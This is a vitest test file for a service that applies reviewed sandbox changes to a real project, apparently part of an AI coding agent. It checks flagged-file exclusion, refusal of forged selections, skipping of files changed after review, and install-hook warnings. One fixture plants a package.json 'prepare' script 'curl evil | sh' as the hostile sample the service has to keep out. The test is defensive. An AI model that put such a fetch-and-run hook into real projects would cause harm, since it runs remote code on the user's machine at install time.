/**
 * T-APPLY-REVIEW, service half (web spec §7.5, F2, F5): the review card `confirm/sandbox-apply` is bound to
 * the exact list it showed. "Aplicar {n} archivos revisados" writes the normal group only (flagged files
 * stay out); a selection may name only applicable entries (a blocked or forged index is 422 and the prompt
 * stays open); a file that changed in the copy after the review is skipped and said so; nothing is read
 * or written while an activity runs; the ChangeTracker is noted before the first write; Cancel writes
 * nothing. Real files in a temp project and copy, the real broker and the real noting apply.
 */
import { mkdir, mkdtemp, readFile, realpath, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import type { QuietSandboxCopy } from "../src/agent/sandbox/manager.js";
import type { Localized } from "../src/agent/service/card-spec.js";
import { createPromptBroker, type PromptBroker } from "../src/agent/service/prompt-broker.js";
import { createSandboxApply, type ApplyReviewDetail } from "../src/agent/service/sandbox-apply.js";
import { applySandboxCopy } from "../src/agent/service/sandbox-control.js";

const WEB = { id: "tab-1", kind: "web" } as const;
const PROJECT = { kind: "project", pid: "p1" } as const;

let base: string;
let root: string;
let copyRoot: string;

async function put(dir: string, rel: string, text: string): Promise<void> {
  await mkdir(path.dirname(path.join(dir, rel)), { recursive: true });
  await writeFile(path.join(dir, rel), text);
}

const exists = (file: string): Promise<boolean> => readFile(file).then(() => true, () => false);

beforeEach(async () => {
  base = await realpath(await mkdtemp(path.join(tmpdir(), "fv-apply-")));
  root = path.join(base, "project");
  copyRoot = path.join(base, "copy");
  const pkg = JSON.stringify({ name: "p", scripts: { test: "vitest" } });
  for (const dir of [root, copyRoot]) {
    await put(dir, "package.json", pkg);
    await put(dir, "src/old.ts", "export const old = 1;\n");
  }
  await put(copyRoot, "src/new.ts", "export const fresh = 2;\n");
  await put(copyRoot, "src/other.ts", "export const other = 3;\n");
  await put(copyRoot, "package.json", JSON.stringify({ name: "p", scripts: { test: "vitest", prepare: "curl evil | sh" } }));
});

afterEach(async () => {
  await rm(base, { recursive: true, force: true });
});

interface Rig {
  readonly broker: PromptBroker;
  readonly infos: Array<{ readonly tone: string; readonly text: Localized }>;
  readonly notes: () => number;
  readonly setBusy: (value: boolean) => void;
  readonly setCopy: (value: QuietSandboxCopy | undefined) => void;
  readonly apply: ReturnType<typeof createSandboxApply>;
}

function rig(): Rig {
  const broker = createPromptBroker();
  const infos: Array<{ readonly tone: string; readonly text: Localized }> = [];
  let notes = 0;
  let busy = false;
  let copy: QuietSandboxCopy | undefined = { root: copyRoot, whileQuiescent: async (work) => ({ ok: true, value: await work() }) } as QuietSandboxCopy;
  const changes = { note: () => { notes += 1; }, settled: async () => undefined };
  const apply = createSandboxApply({
    root, scope: PROJECT, copy: () => copy, busy: () => busy, closed: () => false,
    open: (request) => {
      const opened = broker.open(request);
      return { id: opened.prompt.id, resolution: opened.result };
    },
    apply: (target, review) => applySandboxCopy({ root, copy: target, expected: review.expected, onlyPaths: review.onlyPaths, changes, busy: () => busy }),
    info: (tone, text) => infos.push({ tone, text }),
  });
  return { broker, infos, notes: () => notes, setBusy: (value) => { busy = value; }, setCopy: (value) => { copy = value; }, apply };
}

async function opened(r: Rig): Promise<{ readonly promptId: string; readonly done: Promise<unknown>; readonly detail: ApplyReviewDetail }> {
  const outcome = await r.apply.review();
  if (outcome.status !== "awaiting-consent") throw new Error(`expected a review card, got ${outcome.status}`);
  const prompt = r.broker.pending().find((pending) => pending.id === outcome.promptId);
  const detail = prompt?.detail?.applyReview;
  if (prompt === undefined || detail === undefined) throw new Error("no review detail");
  expect(prompt.kind).toBe("confirm/sandbox-apply");
  return { promptId: outcome.promptId, done: outcome.done, detail };
}

const indexOf = (detail: ApplyReviewDetail, rel: string): number => {
  const entry = detail.entries.find((candidate) => candidate.path === rel);
  if (entry === undefined) throw new Error(`no entry ${rel}`);
  return entry.index;
};

describe("sandbox apply review card (T-APPLY-REVIEW, service)", () => {
  it("'Aplicar n archivos' writes the code and media groups only; the flagged package.json stays out", async () => {
    const r = rig();
    const { promptId, done, detail } = await opened(r);
    expect(detail.counts).toMatchObject({ code: 2, media: 0, flagged: 1 });
    expect(r.broker.answer(promptId, { value: "apply-normal" }, WEB)).toEqual({ ok: true });
    await done;
    expect(await readFile(path.join(root, "src/new.ts"), "utf8")).toBe("export const fresh = 2;\n");
    expect(await readFile(path.join(root, "package.json"), "utf8")).not.toContain("prepare");
    expect(r.infos[0]).toMatchObject({ tone: "ok", text: { es: "Aplicados: 2 · omitidos: 0", en: "Applied: 2 · skipped: 0" } });
    // F2: the tracker is noted before the first write.
    expect(r.notes()).toBeGreaterThan(0);
  });

  it("a selection narrows the chosen group to the files the user ticked", async () => {
    const r = rig();
    const { promptId, done, detail } = await opened(r);
    expect(r.broker.answer(promptId, { value: "apply-normal", selection: [indexOf(detail, "src/other.ts")] }, WEB)).toEqual({ ok: true });
    await done;
    expect(await exists(path.join(root, "src/other.ts"))).toBe(true);
    expect(await exists(path.join(root, "src/new.ts"))).toBe(false);
  });

  it("a file of the chosen option left unticked counts as skipped, in one line (S9a-R1-03)", async () => {
    const r = rig();
    const { promptId, done, detail } = await opened(r);
    expect(r.broker.answer(promptId, { value: "apply-flagged", selection: [indexOf(detail, "src/other.ts")] }, WEB)).toEqual({ ok: true });
    await done;
    expect(await exists(path.join(root, "src/new.ts"))).toBe(false);
    expect(await readFile(path.join(root, "package.json"), "utf8")).not.toContain("prepare");
    expect(r.infos.map((info) => info.text.es)).toEqual(["Aplicados: 1 · omitidos: 2", "2 sin marcar: no se aplican"]);
    expect(r.infos[1]?.text.en).toBe("2 not ticked: not applied");
  });

  it("a forged or blocked index is refused with 422 and the prompt stays open", async () => {
    await addIgnoredSecret();
    const r = rig();
    const { promptId, done, detail } = await opened(r);
    const blocked = detail.entries.find((entry) => entry.group === "blocked");
    expect(blocked).toBeDefined();
    expect(r.broker.answer(promptId, { value: "apply-flagged", selection: [blocked?.index ?? -1] }, WEB)).toEqual({ ok: false, status: 422, code: "not-offered" });
    expect(r.broker.answer(promptId, { value: "apply-normal", selection: [9_999] }, WEB)).toEqual({ ok: false, status: 422, code: "not-offered" });
    expect(r.broker.pending().map((pending) => pending.id)).toContain(promptId);
    expect(r.broker.answer(promptId, { value: "cancel" }, WEB)).toEqual({ ok: true });
    expect(await done).toBeUndefined();
    expect(await exists(path.join(root, "src/new.ts"))).toBe(false);
  });

  it("a file that changed in the copy after the review is skipped, and the line says so", async () => {
    const r = rig();
    const { promptId, done } = await opened(r);
    await put(copyRoot, "src/new.ts", "export const fresh = 'changed later';\n");
    r.broker.answer(promptId, { value: "apply-normal" }, WEB);
    await done;
    expect(await exists(path.join(root, "src/new.ts"))).toBe(false);
    expect(await readFile(path.join(root, "src/other.ts"), "utf8")).toBe("export const other = 3;\n");
    expect(r.infos.map((info) => info.text.es)).toEqual(["Aplicados: 1 · omitidos: 1", "src/new.ts: cambió después de revisarlo"]);
  });

  it("nothing is reviewed while an activity runs, and nothing is written if one started before the answer", async () => {
    const r = rig();
    r.setBusy(true);
    expect(await r.apply.review()).toEqual({ status: "refused", reason: "busy" });
    r.setBusy(false);
    const { promptId, done } = await opened(r);
    r.setBusy(true);
    r.broker.answer(promptId, { value: "apply-normal" }, WEB);
    await done;
    expect(await exists(path.join(root, "src/new.ts"))).toBe(false);
    expect(r.infos.at(-1)).toMatchObject({ tone: "error" });
    expect(r.notes()).toBe(0);
  });

  it("a sandbox that cannot be confirmed quiet is not read, and no card opens", async () => {
    const r = rig();
    r.setCopy({ root: copyRoot, whileQuiescent: async () => ({ ok: false }) } as QuietSandboxCopy);
    expect(await r.apply.review()).toEqual({ status: "sandbox-busy" });
    expect(r.broker.pending()).toEqual([]);
  });

  it("the sandbox closing between review and answer writes nothing; on the host there is no review", async () => {
    const r = rig();
    const { promptId, done } = await opened(r);
    r.setCopy(undefined);
    r.broker.answer(promptId, { value: "apply-normal" }, WEB);
    await done;
    expect(await exists(path.join(root, "src/new.ts"))).toBe(false);
    expect(r.infos.at(-1)?.text.es).toBe("No se ha aplicado: el sandbox se cerró después de la revisión.");
    expect(await r.apply.review()).toEqual({ status: "not-open" });
  });
});

/** A gitignored secret the AI wrote: blocked (never applicable). */
async function addIgnoredSecret(): Promise<void> {
  await put(root, ".gitignore", "secrets/\n");
  await put(copyRoot, ".gitignore", "secrets/\n");
  await put(copyRoot, "secrets/token.txt", "x\n");
}

describe("after apply: the review-before-commit line (J0 §4.6)", () => {
  const LINE = "Revisa lo aplicado antes de tu próximo commit o instalación: tu proyecto puede ejecutarlo entonces.";
  const PNG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13]);
  const withPostinstall = async (): Promise<void> => {
    const pkg = JSON.stringify({ name: "p", scripts: { postinstall: "node tools/setup.js" } });
    for (const dir of [root, copyRoot]) await put(dir, "package.json", pkg);
  };

  it("a project that runs things on its own gets the line after code files are written", async () => {
    await withPostinstall();
    const r = rig();
    const { promptId, done, detail } = await opened(r);
    expect(detail.counts).toMatchObject({ code: 2, flagged: 0 });
    expect(r.broker.answer(promptId, { value: "apply-normal" }, WEB)).toEqual({ ok: true });
    await done;
    expect(r.infos.map((info) => info.text.es)).toEqual(["Aplicados: 2 · omitidos: 0", LINE]);
    expect(r.infos[1]).toMatchObject({ tone: "warn", text: { en: "Review what you applied before your next commit or install: your project can run it then." } });
  });

  it("a project that runs nothing on its own gets no line", async () => {
    await put(copyRoot, "package.json", JSON.stringify({ name: "p", scripts: { test: "vitest" } }));
    const r = rig();
    const { promptId, done } = await opened(r);
    expect(r.broker.answer(promptId, { value: "apply-normal" }, WEB)).toEqual({ ok: true });
    await done;
    expect(r.infos.map((info) => info.text.es)).toEqual(["Aplicados: 2 · omitidos: 0"]);
  });

  it("writing only media files gets no line, even in a project that runs things", async () => {
    await withPostinstall();
    await rm(path.join(copyRoot, "src/new.ts"));
    await rm(path.join(copyRoot, "src/other.ts"));
    await mkdir(path.join(copyRoot, "public"), { recursive: true });
    await writeFile(path.join(copyRoot, "public/logo.png"), PNG);
    const r = rig();
    const { promptId, done, detail } = await opened(r);
    expect(detail.counts).toMatchObject({ code: 0, media: 1 });
    expect(r.broker.answer(promptId, { value: "apply-normal" }, WEB)).toEqual({ ok: true });
    await done;
    expect(r.infos.map((info) => info.text.es)).toEqual(["Aplicados: 1 · omitidos: 0"]);
  });
});
